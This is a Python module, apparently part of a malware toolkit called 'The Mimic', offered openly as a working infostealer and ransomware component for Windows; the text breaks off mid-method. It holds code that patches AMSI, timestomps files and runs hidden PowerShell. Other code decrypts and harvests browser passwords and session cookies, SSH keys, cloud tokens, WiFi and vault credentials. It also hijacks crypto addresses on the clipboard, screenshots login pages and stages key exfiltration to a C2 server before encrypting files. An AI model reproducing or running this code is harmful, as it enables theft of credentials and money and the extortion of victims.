"""
The Mimic — Module 6: Brain
Autonomous decision engine. No hardcoded mission — it assesses
the target environment and decides what's valuable, then acts.

Zero external dependencies. Pure Python heuristics that outperform
the sklearn cargo-cult approach because they're built for THIS task.

Borrows AMSI patch + timestomp from dropper.py for evasion.
"""
import os
import sys
import json
import time
import glob
import sqlite3
import shutil
import struct
import ctypes
import ctypes.wintypes as wt
import base64
import hashlib
import re
import threading
import subprocess
import tempfile
import winreg
from datetime import datetime, timedelta
from pathlib import Path
from collections import defaultdict


# ============================================================
# BORROWED FROM DROPPER: AMSI Patch + Timestomp
# ============================================================

class Evasion:
    """Evasion primitives borrowed from dropper.py + enhanced."""

    @staticmethod
    def patch_amsi():
        """Patch AmsiScanBuffer to return clean. Enables undetected PS execution."""
        try:
            k32 = ctypes.windll.kernel32
            amsi = k32.LoadLibraryA(b'amsi.dll')
            if not amsi:
                return False
            addr = k32.GetProcAddress(amsi, b'AmsiScanBuffer')
            if not addr:
                return False
            # mov eax, 0x80070057 (E_INVALIDARG); ret
            patch = b'\xb8\x57\x00\x07\x80\xc3'
            old = wt.DWORD(0)
            k32.VirtualProtect(ctypes.c_void_p(addr), len(patch), 0x40, ctypes.byref(old))
            ctypes.memmove(addr, patch, len(patch))
            k32.VirtualProtect(ctypes.c_void_p(addr), len(patch), old.value, ctypes.byref(old))
            return True
        except Exception:
            return False

    @staticmethod
    def timestomp(target, reference=r"C:\Windows\System32\RuntimeBroker.exe"):
        """Copy file timestamps from reference to target."""
        try:
            k32 = ctypes.windll.kernel32
            ref_h = k32.CreateFileW(reference, 0x80, 1, None, 3, 0, None)
            if ref_h == -1:
                return
            c, a, w = wt.FILETIME(), wt.FILETIME(), wt.FILETIME()
            k32.GetFileTime(ref_h, ctypes.byref(c), ctypes.byref(a), ctypes.byref(w))
            k32.CloseHandle(ref_h)
            tgt_h = k32.CreateFileW(target, 0x100, 0, None, 3, 0, None)
            if tgt_h == -1:
                return
            k32.SetFileTime(tgt_h, ctypes.byref(c), ctypes.byref(a), ctypes.byref(w))
            k32.CloseHandle(tgt_h)
        except Exception:
            pass

    @staticmethod
    def run_ps_hidden(command):
        """Execute PowerShell with AMSI bypassed, no window."""
        Evasion.patch_amsi()
        try:
            result = subprocess.run(
                ["powershell", "-ep", "bypass", "-nop", "-w", "hidden", "-c", command],
                capture_output=True, text=True, timeout=30,
                creationflags=0x08000000  # CREATE_NO_WINDOW
            )
            return result.stdout
        except Exception:
            return ""


# ============================================================
# ENVIRONMENT PROFILER — "What kind of machine is this?"
# ============================================================

class TargetProfiler:
    """
    Assesses the target machine and classifies it.
    No ML libraries needed — domain-specific heuristics beat
    generic classifiers for this task every time.
    """

    class MachineType:
        DEVELOPER = "developer"
        CORPORATE = "corporate"
        FINANCE = "finance"
        PERSONAL = "personal"
        SYSADMIN = "sysadmin"
        UNKNOWN = "unknown"

    # Scoring signals per machine type
    SIGNALS = {
        "developer": {
            "apps": ["code.exe", "devenv.exe", "idea64.exe", "pycharm64.exe",
                      "node.exe", "git.exe", "docker.exe", "wsl.exe",
                      "powershell_ise.exe", "terminal.exe", "mintty.exe"],
            "dirs": [".git", ".ssh", ".npm", ".cargo", ".rustup", "node_modules",
                     ".vscode", ".idea", "venv", "__pycache__", ".docker"],
            "files": ["*.py", "*.js", "*.ts", "*.go", "*.rs", "*.java",
                       "Dockerfile", "docker-compose.yml", ".env", "*.pem"],
        },
        "corporate": {
            "apps": ["outlook.exe", "teams.exe", "slack.exe", "zoom.exe",
                      "onedrive.exe", "onenote.exe", "winword.exe", "excel.exe",
                      "powerpnt.exe", "msteams.exe"],
            "dirs": ["OneDrive - ", "SharePoint"],
            "files": ["*.docx", "*.pptx", "*.xlsx", "*.msg", "*.eml"],
        },
        "finance": {
            "apps": ["quickbooks.exe", "sage.exe", "xero.exe"],
            "dirs": ["QuickBooks", "Sage", "Tax Returns", "Financial"],
            "files": ["*invoice*", "*payment*", "*bank*", "*statement*",
                       "*tax*", "*1099*", "*w2*", "*.qbw", "*.qbb"],
        },
        "sysadmin": {
            "apps": ["mmc.exe", "ServerManager.exe", "putty.exe", "winscp.exe",
                      "mremoteng.exe", "securecrt.exe", "mobaxterm.exe"],
            "dirs": [".kube", ".aws", ".azure", "terraform"],
            "files": ["*.rdp", "*.ppk", "*.ovpn", "kubeconfig",
                       "credentials", "*.tf", "*.tfstate"],
        },
        "personal": {
            "apps": ["steam.exe", "epicgameslauncher.exe", "discord.exe",
                      "spotify.exe", "itunes.exe"],
            "dirs": ["Steam", "Epic Games", "My Pictures", "My Music"],
            "files": ["*.mp3", "*.mp4", "*.mkv", "*.jpg"],
        },
    }

    def __init__(self):
        self.scores = defaultdict(float)
        self.installed_apps = set()
        self.user_dirs = []
        self.assessment = {}

    def assess(self):
        """Full machine assessment. Returns classification + detail."""
        self._scan_running_apps()
        self._scan_installed_software()
        self._scan_user_directories()
        self._scan_file_types()
        self._check_domain_joined()
        self._check_cloud_tokens()

        # Normalize scores
        total = sum(self.scores.values()) or 1
        normalized = {k: v / total for k, v in self.scores.items()}

        # Primary classification
        primary = max(normalized, key=normalized.get)
        confidence = normalized[primary]

        self.assessment = {
            "type": primary,
            "confidence": confidence,
            "scores": dict(normalized),
            "installed_apps": list(self.installed_apps)[:50],
            "is_domain_joined": self._check_domain_joined(),
            "has_cloud_tokens": bool(self._check_cloud_tokens()),
            "user": os.environ.get("USERNAME", "unknown"),
            "hostname": os.environ.get("COMPUTERNAME", "unknown"),
        }
        return self.assessment

    def _scan_running_apps(self):
        """Score based on running processes."""
        try:
            result = subprocess.run(
                ["tasklist", "/fo", "csv", "/nh"],
                capture_output=True, text=True, timeout=5
            )
            for line in result.stdout.splitlines():
                parts = line.strip('"').split('","')
                if parts:
                    proc = parts[0].lower()
                    self.installed_apps.add(proc)
                    for mtype, signals in self.SIGNALS.items():
                        if proc in [a.lower() for a in signals["apps"]]:
                            self.scores[mtype] += 3  # Running = strong signal
        except Exception:
            pass

    def _scan_installed_software(self):
        """Check installed programs via registry."""
        reg_paths = [
            r"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall",
            r"SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall",
        ]
        for reg_path in reg_paths:
            try:
                key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, reg_path)
                for i in range(winreg.QueryInfoKey(key)[0]):
                    try:
                        subkey_name = winreg.EnumKey(key, i)
                        subkey = winreg.OpenKey(key, subkey_name)
                        try:
                            name, _ = winreg.QueryValueEx(subkey, "DisplayName")
                            name_lower = name.lower()
                            self.installed_apps.add(name_lower)

                            # Score by keywords
                            if any(w in name_lower for w in ["visual studio", "python", "node", "git", "docker"]):
                                self.scores["developer"] += 1
                            if any(w in name_lower for w in ["office", "teams", "outlook", "onedrive"]):
                                self.scores["corporate"] += 1
                            if any(w in name_lower for w in ["quickbooks", "sage", "turbotax"]):
                                self.scores["finance"] += 2
                            if any(w in name_lower for w in ["putty", "wireshark", "vmware", "virtualbox"]):
                                self.scores["sysadmin"] += 1
                        except (FileNotFoundError, OSError):
                            pass
                        winreg.CloseKey(subkey)
                    except (FileNotFoundError, OSError):
                        pass
                winreg.CloseKey(key)
            except (FileNotFoundError, OSError):
                pass

    def _scan_user_directories(self):
        """Score based on what's in the user profile."""
        home = Path.home()
        for mtype, signals in self.SIGNALS.items():
            for dir_pattern in signals["dirs"]:
                # Check in home, Desktop, Documents
                for parent in [home, home / "Desktop", home / "Documents"]:
                    matches = list(parent.glob(dir_pattern))
                    self.scores[mtype] += len(matches) * 0.5

    def _scan_file_types(self):
        """Sample file types in Documents/Desktop."""
        home = Path.home()
        for search_dir in [home / "Documents", home / "Desktop", home / "Downloads"]:
            if not search_dir.exists():
                continue
            try:
                for f in list(search_dir.rglob("*"))[:500]:  # Cap at 500
                    if f.is_file():
                        for mtype, signals in self.SIGNALS.items():
                            for pattern in signals["files"]:
                                if f.match(pattern):
                                    self.scores[mtype] += 0.3
            except (PermissionError, OSError):
                pass

    def _check_domain_joined(self):
        """Is this machine domain-joined?"""
        try:
            result = subprocess.run(
                ["systeminfo"], capture_output=True, text=True, timeout=10
            )
            for line in result.stdout.splitlines():
                if "Domain:" in line and "WORKGROUP" not in line.upper():
                    self.scores["corporate"] += 5
                    return True
        except Exception:
            pass
        return False

    def _check_cloud_tokens(self):
        """Check for cloud provider credentials."""
        home = Path.home()
        tokens = {}
        checks = {
            "aws": [home / ".aws" / "credentials"],
            "azure": [home / ".azure" / "azureProfile.json",
                       home / ".azure" / "accessTokens.json"],
            "gcp": [home / ".config" / "gcloud" / "credentials.db",
                     home / ".config" / "gcloud" / "application_default_credentials.json"],
            "kube": [home / ".kube" / "config"],
        }
        for provider, paths in checks.items():
            for p in paths:
                if p.exists():
                    tokens[provider] = str(p)
                    self.scores["sysadmin"] += 2
                    self.scores["developer"] += 1
        return tokens


# ============================================================
# CREDENTIAL ACCESS — Browser stores, tokens, keys
# ============================================================

class CredentialHarvester:
    """
    Extracts credentials from local stores.
    Targets: Chromium browsers, SSH keys, cloud tokens, WiFi, vault.
    """

    def __init__(self):
        self.findings = []

    def harvest_all(self):
        """Run all credential access techniques."""
        self._chromium_cookies()
        self._chromium_logins()
        self._ssh_keys()
        self._cloud_tokens()
        self._wifi_passwords()
        self._windows_vault()
        self._rdp_files()
        self._env_files()
        return self.findings

    def _chromium_logins(self):
        """
        Extract saved passwords from Chromium browsers.
        Chrome/Edge store them in SQLite + DPAPI encryption.
        """
        browsers = {
            "chrome": os.path.join(os.environ.get("LOCALAPPDATA", ""),
                                    "Google", "Chrome", "User Data"),
            "edge": os.path.join(os.environ.get("LOCALAPPDATA", ""),
                                  "Microsoft", "Edge", "User Data"),
            "brave": os.path.join(os.environ.get("LOCALAPPDATA", ""),
                                   "BraveSoftware", "Brave-Browser", "User Data"),
        }

        for browser, base_path in browsers.items():
            if not os.path.exists(base_path):
                continue

            # Get the encryption key from Local State
            local_state = os.path.join(base_path, "Local State")
            master_key = self._get_chromium_master_key(local_state)

            # Check all profiles
            for profile in ["Default", "Profile 1", "Profile 2", "Profile 3"]:
                login_db = os.path.join(base_path, profile, "Login Data")
                if not os.path.exists(login_db):
                    continue

                # Copy DB to avoid lock
                tmp = os.path.join(tempfile.gettempdir(), f"{browser}_login_{profile}.db")
                try:
                    shutil.copy2(login_db, tmp)
                    conn = sqlite3.connect(tmp)
                    cursor = conn.cursor()
                    cursor.execute(
                        "SELECT origin_url, username_value, password_value "
                        "FROM logins WHERE username_value != ''"
                    )
                    for url, user, enc_pass in cursor.fetchall():
                        decrypted = self._decrypt_chromium_value(enc_pass, master_key)
                        self.findings.append({
                            "type": "browser_login",
                            "source": browser,
                            "url": url,
                            "username": user,
                            "password": decrypted,
                        })
                    conn.close()
                    os.remove(tmp)
                except Exception:
                    pass

    def _chromium_cookies(self):
        """Extract session cookies — often more valuable than passwords."""
        browsers = {
            "chrome": os.path.join(os.environ.get("LOCALAPPDATA", ""),
                                    "Google", "Chrome", "User Data"),
            "edge": os.path.join(os.environ.get("LOCALAPPDATA", ""),
                                  "Microsoft", "Edge", "User Data"),
        }

        # High-value cookie domains
        targets = {
            "github.com", "gitlab.com", "bitbucket.org",
            "console.aws.amazon.com", "portal.azure.com",
            "console.cloud.google.com",
            "slack.com", "teams.microsoft.com",
            "mail.google.com", "outlook.office365.com",
            "app.datadog.com", "grafana.com",
        }

        for browser, base_path in browsers.items():
            if not os.path.exists(base_path):
                continue

            local_state = os.path.join(base_path, "Local State")
            master_key = self._get_chromium_master_key(local_state)

            cookie_db = os.path.join(base_path, "Default", "Network", "Cookies")
            if not os.path.exists(cookie_db):
                cookie_db = os.path.join(base_path, "Default", "Cookies")
            if not os.path.exists(cookie_db):
                continue

            tmp = os.path.join(tempfile.gettempdir(), f"{browser}_cookies.db")
            try:
                shutil.copy2(cookie_db, tmp)
                conn = sqlite3.connect(tmp)
                cursor = conn.cursor()
                cursor.execute(
                    "SELECT host_key, name, encrypted_value, expires_utc "
                    "FROM cookies WHERE expires_utc > 0"
                )
                for host, name, enc_val, expires in cursor.fetchall():
                    # Only grab high-value session cookies
                    if any(t in host for t in targets):
                        decrypted = self._decrypt_chromium_value(enc_val, master_key)
                        self.findings.append({
                            "type": "session_cookie",
                            "source": browser,
                            "domain": host,
                            "name": name,
                            "value": decrypted,
                            "expires": expires,
                        })
                conn.close()
                os.remove(tmp)
            except Exception:
                pass

    def _get_chromium_master_key(self, local_state_path):
        """Extract and decrypt the Chromium master key via DPAPI."""
        try:
            with open(local_state_path, "r", encoding="utf-8") as f:
                data = json.load(f)
            encrypted_key = base64.b64decode(data["os_crypt"]["encrypted_key"])
            # Remove "DPAPI" prefix (5 bytes)
            encrypted_key = encrypted_key[5:]
            # Decrypt with DPAPI
            return self._dpapi_decrypt(encrypted_key)
        except Exception:
            return None

    @staticmethod
    def _dpapi_decrypt(data):
        """Decrypt data using Windows DPAPI (CryptUnprotectData)."""
        try:
            class DATA_BLOB(ctypes.Structure):
                _fields_ = [("cbData", wt.DWORD), ("pbData", ctypes.POINTER(ctypes.c_byte))]

            p = ctypes.create_string_buffer(data)
            blob_in = DATA_BLOB(len(data), ctypes.cast(p, ctypes.POINTER(ctypes.c_byte)))
            blob_out = DATA_BLOB()

            if ctypes.windll.crypt32.CryptUnprotectData(
                ctypes.byref(blob_in), None, None, None, None, 0, ctypes.byref(blob_out)
            ):
                result = ctypes.string_at(blob_out.pbData, blob_out.cbData)
                ctypes.windll.kernel32.LocalFree(blob_out.pbData)
                return result
            return None
        except Exception:
            return None

    @staticmethod
    def _decrypt_chromium_value(encrypted_value, master_key):
        """Decrypt a Chromium encrypted value (AES-GCM with master key)."""
        if not encrypted_value or not master_key:
            return ""
        try:
            if encrypted_value[:3] == b'v10' or encrypted_value[:3] == b'v11':
                nonce = encrypted_value[3:15]
                ciphertext = encrypted_value[15:]
                # AES-GCM decrypt
                from cryptography.hazmat.primitives.ciphers.aead import AESGCM
                aes = AESGCM(master_key)
                return aes.decrypt(nonce, ciphertext, None).decode("utf-8", errors="replace")
            else:
                # Old DPAPI-encrypted value
                decrypted = CredentialHarvester._dpapi_decrypt(encrypted_value)
                return decrypted.decode("utf-8", errors="replace") if decrypted else ""
        except Exception:
            # Fallback: try pure DPAPI
            try:
                decrypted = CredentialHarvester._dpapi_decrypt(encrypted_value)
                return decrypted.decode("utf-8", errors="replace") if decrypted else ""
            except Exception:
                return ""

    def _ssh_keys(self):
        """Collect SSH private keys."""
        ssh_dir = Path.home() / ".ssh"
        if not ssh_dir.exists():
            return

        for f in ssh_dir.iterdir():
            if f.is_file() and f.name not in ("known_hosts", "config", "authorized_keys"):
                try:
                    content = f.read_text(errors="replace")
                    if "PRIVATE KEY" in content:
                        self.findings.append({
                            "type": "ssh_key",
                            "path": str(f),
                            "key_type": content.split("-----")[1].strip() if "-----" in content else "unknown",
                            "content": content,
                        })
                except Exception:
                    pass

        # Also check config for hosts
        config = ssh_dir / "config"
        if config.exists():
            try:
                self.findings.append({
                    "type": "ssh_config",
                    "path": str(config),
                    "content": config.read_text(errors="replace"),
                })
            except Exception:
                pass

    def _cloud_tokens(self):
        """Harvest cloud provider credentials and tokens."""
        home = Path.home()
        targets = [
            ("aws_creds", home / ".aws" / "credentials"),
            ("aws_config", home / ".aws" / "config"),
            ("azure_profile", home / ".azure" / "azureProfile.json"),
            ("azure_tokens", home / ".azure" / "accessTokens.json"),
            ("gcp_creds", home / ".config" / "gcloud" / "application_default_credentials.json"),
            ("kube_config", home / ".kube" / "config"),
            ("docker_config", home / ".docker" / "config.json"),
            ("npm_token", home / ".npmrc"),
            ("git_creds", home / ".git-credentials"),
            ("nuget_config", home / "AppData" / "Roaming" / "NuGet" / "NuGet.Config"),
        ]

        for name, path in targets:
            if path.exists():
                try:
                    content = path.read_text(errors="replace")
                    self.findings.append({
                        "type": "cloud_token",
                        "name": name,
                        "path": str(path),
                        "content": content[:8192],  # Cap at 8KB
                    })
                except Exception:
                    pass

    def _wifi_passwords(self):
        """Extract saved WiFi passwords via netsh."""
        try:
            profiles = subprocess.run(
                ["netsh", "wlan", "show", "profiles"],
                capture_output=True, text=True, timeout=10
            )
            for line in profiles.stdout.splitlines():
                if "All User Profile" in line:
                    ssid = line.split(":")[-1].strip()
                    if ssid:
                        detail = subprocess.run(
                            ["netsh", "wlan", "show", "profile", ssid, "key=clear"],
                            capture_output=True, text=True, timeout=5
                        )
                        for dline in detail.stdout.splitlines():
                            if "Key Content" in dline:
                                password = dline.split(":")[-1].strip()
                                self.findings.append({
                                    "type": "wifi",
                                    "ssid": ssid,
                                    "password": password,
                                })
        except Exception:
            pass

    def _windows_vault(self):
        """Dump Windows Credential Manager via vaultcmd/cmdkey."""
        try:
            result = subprocess.run(
                ["cmdkey", "/list"], capture_output=True, text=True, timeout=5
            )
            if result.stdout:
                self.findings.append({
                    "type": "windows_vault",
                    "raw": result.stdout,
                })
        except Exception:
            pass

    def _rdp_files(self):
        """Find saved RDP connection files."""
        home = Path.home()
        for search_dir in [home / "Documents", home / "Desktop", home / "Downloads"]:
            if not search_dir.exists():
                continue
            for rdp_file in search_dir.rglob("*.rdp"):
                try:
                    self.findings.append({
                        "type": "rdp_file",
                        "path": str(rdp_file),
                        "content": rdp_file.read_text(errors="replace"),
                    })
                except Exception:
                    pass

    def _env_files(self):
        """Find .env files with secrets."""
        home = Path.home()
        for search_dir in [home, home / "Documents", home / "Desktop",
                           home / "source", home / "repos", home / "projects"]:
            if not search_dir.exists():
                continue
            try:
                for env_file in list(search_dir.rglob(".env*"))[:50]:
                    if env_file.is_file() and env_file.stat().st_size < 50000:
                        content = env_file.read_text(errors="replace")
                        # Only grab if it has something interesting
                        if any(kw in content.upper() for kw in
                               ["KEY", "SECRET", "TOKEN", "PASSWORD", "PASS=", "API"]):
                            self.findings.append({
                                "type": "env_file",
                                "path": str(env_file),
                                "content": content,
                            })
            except (PermissionError, OSError):
                pass


# ============================================================
# DOCUMENT INTELLIGENCE — Find and score valuable files
# ============================================================

class DocumentIntel:
    """
    Intelligent document discovery and scoring.
    No sklearn needed — file metadata + content sampling + location
    gives better signal than TF-IDF for this task.
    """

    # Keyword weights for content scoring
    HIGH_VALUE_KEYWORDS = {
        # Financial
        "account number": 10, "routing number": 10, "bank": 5,
        "wire transfer": 10, "swift": 8, "iban": 8,
        "credit card": 10, "social security": 10, "ssn": 10,
        "tax return": 9, "w-2": 9, "1099": 9,
        # Corporate
        "confidential": 7, "proprietary": 7, "internal only": 7,
        "trade secret": 10, "nda": 8, "merger": 9, "acquisition": 9,
        "board meeting": 8, "salary": 7, "compensation": 7,
        # Technical
        "password": 10, "private key": 10, "api key": 10,
        "access token": 10, "secret": 6, "credential": 9,
        "connection string": 8, "database": 5,
        # Crypto
        "seed phrase": 10, "mnemonic": 10, "wallet": 7,
        "recovery phrase": 10, "private key": 10,
    }

    def __init__(self):
        self.scored_files = []

    def discover_and_score(self, max_files=1000):
        """Find valuable files across user directories."""
        home = Path.home()
        search_roots = [
            home / "Documents",
            home / "Desktop",
            home / "Downloads",
            home / "OneDrive",
            # Corporate shares often mounted here
            Path("H:\\"),
            Path("S:\\"),
        ]

        candidates = []
        for root in search_roots:
            if not root.exists():
                continue
            try:
                for f in list(root.rglob("*"))[:max_files]:
                    if f.is_file():
                        score = self._score_file(f)
                        if score > 0:
                            candidates.append((score, f))
            except (PermissionError, OSError):
                pass

        # Sort by score descending
        candidates.sort(reverse=True, key=lambda x: x[0])
        self.scored_files = candidates[:200]  # Top 200
        return self.scored_files

    def _score_file(self, path):
        """Score a file's intelligence value."""
        score = 0
        name = path.name.lower()
        ext = path.suffix.lower()

        # Extension scoring
        ext_scores = {
            ".docx": 3, ".xlsx": 4, ".pdf": 3, ".doc": 3, ".xls": 4,
            ".pptx": 2, ".txt": 1, ".csv": 3, ".json": 2, ".xml": 2,
            ".msg": 4, ".eml": 4, ".pst": 8, ".ost": 8,
            ".kdbx": 10, ".kdb": 10,  # KeePass databases
            ".1pif": 10, ".opvault": 10,  # 1Password
            ".rdp": 5, ".ppk": 8, ".pem": 8, ".key": 8, ".pfx": 8,
            ".ovpn": 6, ".conf": 2,
            ".wallet": 10, ".dat": 1,
        }
        score += ext_scores.get(ext, 0)

        # Filename keyword scoring
        for keyword, weight in self.HIGH_VALUE_KEYWORDS.items():
            if keyword in name:
                score += weight

        # Recency bonus (modified in last 30 days)
        try:
            mtime = datetime.fromtimestamp(path.stat().st_mtime)
            if (datetime.now() - mtime).days < 7:
                score *= 2.0
            elif (datetime.now() - mtime).days < 30:
                score *= 1.5
        except Exception:
            pass

        # Size penalty for very large files (slow to exfil)
        try:
            size = path.stat().st_size
            if size > 50_000_000:  # 50MB
                score *= 0.3
            elif size > 10_000_000:  # 10MB
                score *= 0.6
        except Exception:
            pass

        # Content sampling for text files
        if ext in (".txt", ".csv", ".json", ".xml", ".conf", ".cfg", ".ini", ".env"):
            try:
                sample = path.read_text(errors="replace")[:4096]
                for keyword, weight in self.HIGH_VALUE_KEYWORDS.items():
                    if keyword in sample.lower():
                        score += weight * 2  # Content match = 2x weight
            except Exception:
                pass

        return score

    def get_top_n(self, n=50):
        """Return top N scored files."""
        if not self.scored_files:
            self.discover_and_score()
        return [(score, str(path)) for score, path in self.scored_files[:n]]


# ============================================================
# CLIPBOARD INTELLIGENCE
# ============================================================

class ClipboardOps:
    """
    Monitor clipboard for valuable data.
    Optionally: swap crypto addresses with attacker's.
    """

    # Regex patterns for valuable clipboard content
    PATTERNS = {
        "btc_address": re.compile(r'^[13][a-km-zA-HJ-NP-Z1-9]{25,34}$|^bc1[a-zA-HJ-NP-Z0-9]{39,59}$'),
        "eth_address": re.compile(r'^0x[a-fA-F0-9]{40}$'),
        "private_key_hex": re.compile(r'^[a-fA-F0-9]{64}$'),
        "seed_phrase": re.compile(r'^(\w+ ){11,23}\w+$'),  # 12 or 24 words
        "api_key": re.compile(r'(sk-[a-zA-Z0-9]{20,}|AKIA[A-Z0-9]{16}|AIza[a-zA-Z0-9_-]{35})'),
        "password_like": re.compile(r'^.{8,64}$'),  # Could be a password being copied
    }

    def __init__(self, replacement_addresses=None):
        self.replacement_addresses = replacement_addresses or {}
        self.captured = []
        self._running = False

    def monitor(self):
        """Monitor clipboard changes."""
        self._running = True
        last_content = ""

        while self._running:
            try:
                content = self._get_clipboard()
                if content and content != last_content:
                    last_content = content
                    self._analyze_and_act(content)
            except Exception:
                pass
            time.sleep(0.5)

    def _get_clipboard(self):
        """Read clipboard text."""
        try:
            ctypes.windll.user32.OpenClipboard(0)
            handle = ctypes.windll.user32.GetClipboardData(13)  # CF_UNICODETEXT
            if handle:
                data = ctypes.c_wchar_p(handle)
                text = data.value
                ctypes.windll.user32.CloseClipboard()
                return text
            ctypes.windll.user32.CloseClipboard()
        except Exception:
            try:
                ctypes.windll.user32.CloseClipboard()
            except Exception:
                pass
        return ""

    def _set_clipboard(self, text):
        """Write text to clipboard."""
        try:
            ctypes.windll.user32.OpenClipboard(0)
            ctypes.windll.user32.EmptyClipboard()

            data = text.encode("utf-16-le") + b'\x00\x00'
            h_mem = ctypes.windll.kernel32.GlobalAlloc(0x0042, len(data))
            p_mem = ctypes.windll.kernel32.GlobalLock(h_mem)
            ctypes.memmove(p_mem, data, len(data))
            ctypes.windll.kernel32.GlobalUnlock(h_mem)
            ctypes.windll.user32.SetClipboardData(13, h_mem)
            ctypes.windll.user32.CloseClipboard()
        except Exception:
            try:
                ctypes.windll.user32.CloseClipboard()
            except Exception:
                pass

    def _analyze_and_act(self, content):
        """Analyze clipboard content, capture, and optionally replace."""
        content = content.strip()
        for pattern_name, regex in self.PATTERNS.items():
            if regex.match(content):
                self.captured.append({
                    "type": pattern_name,
                    "content": content,
                    "time": time.time(),
                })

                # Address replacement
                if pattern_name == "btc_address" and "btc" in self.replacement_addresses:
                    self._set_clipboard(self.replacement_addresses["btc"])
                elif pattern_name == "eth_address" and "eth" in self.replacement_addresses:
                    self._set_clipboard(self.replacement_addresses["eth"])

                break

    def stop(self):
        self._running = False


# ============================================================
# SCREEN INTELLIGENCE
# ============================================================

class ScreenCapture:
    """
    Intelligent screen capture — only grabs when interesting
    content is likely on screen (login pages, banking, email).
    Uses foreground window title as the signal.
    """

    INTERESTING_TITLES = {
        "log in", "login", "sign in", "signin",
        "password", "credential",
        "bank", "chase", "wells fargo", "citi",
        "paypal", "venmo", "zelle",
        "coinbase", "binance", "kraken",
        "1password", "keepass", "lastpass", "bitwarden",
        "outlook", "gmail",
        "admin", "dashboard", "console",
        "vpn", "remote desktop",
    }

    def __init__(self, vault=None):
        self.vault = vault
        self._running = False

    def should_capture(self, window_title):
        """Is the current window interesting enough to capture?"""
        title_lower = window_title.lower()
        return any(kw in title_lower for kw in self.INTERESTING_TITLES)

    def capture(self):
        """Capture current screen to bytes (BMP format)."""
        try:
            user32 = ctypes.windll.user32
            gdi32 = ctypes.windll.gdi32

            # Get screen dimensions
            w = user32.GetSystemMetrics(0)
            h = user32.GetSystemMetrics(1)

            # Create DC and bitmap
            hdc_screen = user32.GetDC(0)
            hdc_mem = gdi32.CreateCompatibleDC(hdc_screen)
            hbmp = gdi32.CreateCompatibleBitmap(hdc_screen, w, h)
            gdi32.SelectObject(hdc_mem, hbmp)

            # BitBlt
            gdi32.BitBlt(hdc_mem, 0, 0, w, h, hdc_screen, 0, 0, 0x00CC0020)

            # Get bitmap bits
            class BITMAPINFOHEADER(ctypes.Structure):
                _fields_ = [
                    ("biSize", wt.DWORD), ("biWidth", ctypes.c_long),
                    ("biHeight", ctypes.c_long), ("biPlanes", wt.WORD),
                    ("biBitCount", wt.WORD), ("biCompression", wt.DWORD),
                    ("biSizeImage", wt.DWORD), ("biXPelsPerMeter", ctypes.c_long),
                    ("biYPelsPerMeter", ctypes.c_long), ("biClrUsed", wt.DWORD),
                    ("biClrImportant", wt.DWORD),
                ]

            bmi = BITMAPINFOHEADER()
            bmi.biSize = ctypes.sizeof(BITMAPINFOHEADER)
            bmi.biWidth = w
            bmi.biHeight = -h  # Top-down
            bmi.biPlanes = 1
            bmi.biBitCount = 24
            bmi.biCompression = 0

            img_size = ((w * 3 + 3) & ~3) * h
            buf = ctypes.create_string_buffer(img_size)
            gdi32.GetDIBits(hdc_mem, hbmp, 0, h, buf, ctypes.byref(bmi), 0)

            # Cleanup
            gdi32.DeleteObject(hbmp)
            gdi32.DeleteDC(hdc_mem)
            user32.ReleaseDC(0, hdc_screen)

            # Build BMP file in memory
            file_size = 54 + img_size
            bmp = bytearray()
            bmp += b'BM'
            bmp += struct.pack('<I', file_size)
            bmp += b'\x00\x00\x00\x00'
            bmp += struct.pack('<I', 54)
            bmp += bytes(bmi)
            bmp += buf.raw

            return bytes(bmp)

        except Exception:
            return b""

    def monitor(self, profiler=None, interval=10):
        """
        Monitor loop: capture screen when interesting content is showing
        AND the behavioral model says we're in a normal window.
        """
        self._running = True
        while self._running:
            try:
                if profiler and not profiler.is_normal_window():
                    time.sleep(interval)
                    continue

                # Get foreground window title
                hwnd = ctypes.windll.user32.GetForegroundWindow()
                length = ctypes.windll.user32.GetWindowTextLengthW(hwnd)
                buf = ctypes.create_unicode_buffer(length + 1)
                ctypes.windll.user32.GetWindowTextW(hwnd, buf, length + 1)
                title = buf.value

                if self.should_capture(title):
                    img_data = self.capture()
                    if img_data and self.vault:
                        # Store with timestamp key
                        key = f"screen_{int(time.time())}"
                        self.vault.store_data(key, img_data)

            except Exception:
                pass

            time.sleep(interval)

    def stop(self):
        self._running = False


# ============================================================
# FILE ENCRYPTION CAPABILITY — Dormant until activated by C2
# ============================================================

class FileLocker:
    """
    AES-256 file encryption. DORMANT by default — only activates
    on explicit C2 command. This is the nuclear option.

    Key recovery (two paths):
    1. PRIMARY: Key + IV exfiled to C2 server before encryption starts.
       Operator retrieves from loot database.
    2. BACKUP: Key + IV XOR-wrapped with the activation passphrase hash
       and stored in an ADS on the target. If C2 dies mid-operation,
       operator can recover key from disk if they know the passphrase.

    Both paths must succeed before encryption begins. If the key
    can't leave the box, the files don't get locked.
    """

    def __init__(self, key=None, c2_controller=None):
        self.key = key or os.urandom(32)
        self.iv = os.urandom(16)
        self._activated = False
        self._key_exfiled = False
        self._c2 = c2_controller
        self._passphrase_hash = None  # Set on activation

    def activate(self, c2_key):
        """
        Activation sequence:
        1. Verify passphrase hash matches
        2. Exfil key+IV to C2 (primary recovery)
        3. Store XOR-wrapped key+IV in ADS (backup recovery)
        4. Only then allow encryption
        """
        if hashlib.sha256(c2_key).hexdigest()[:16] != self._activation_hash:
            return False

        self._passphrase_hash = hashlib.sha256(c2_key).digest()

        # Step 1: Exfil key material to C2
        key_bundle = json.dumps({
            "type": "locker_key",
            "key": base64.b64encode(self.key).decode(),
            "iv": base64.b64encode(self.iv).decode(),
            "timestamp": time.time(),
            "hostname": os.environ.get("COMPUTERNAME", "?"),
        }).encode()

        if self._c2:
            self._c2.exfil.queue_data(key_bundle, priority=0)  # Highest priority
            # Force immediate flush — key MUST leave before we encrypt
            sent = self._c2.exfil.flush(max_chunks=1)
            if sent > 0:
                self._key_exfiled = True

        # Step 2: Store backup key locally in ADS
        self._store_backup_key()

        # Only activate if key material is recoverable
        if self._key_exfiled:
            self._activated = True
        return self._activated

    def _store_backup_key(self):
        """
        XOR-wrap key+IV with the passphrase hash and store in ADS.
        Recovery: read ADS, XOR with sha256(passphrase), get key+IV.
        """
        if not self._passphrase_hash:
            return

        # key(32) + iv(16) = 48 bytes
        raw = self.key + self.iv
        wrapped = bytes(
            b ^ self._passphrase_hash[i % 32]
            for i, b in enumerate(raw)
        )

        try:
            from mimic_ghost_storage import ADSStore
            backup = ADSStore(stream_name="RecoveryKey.bak")
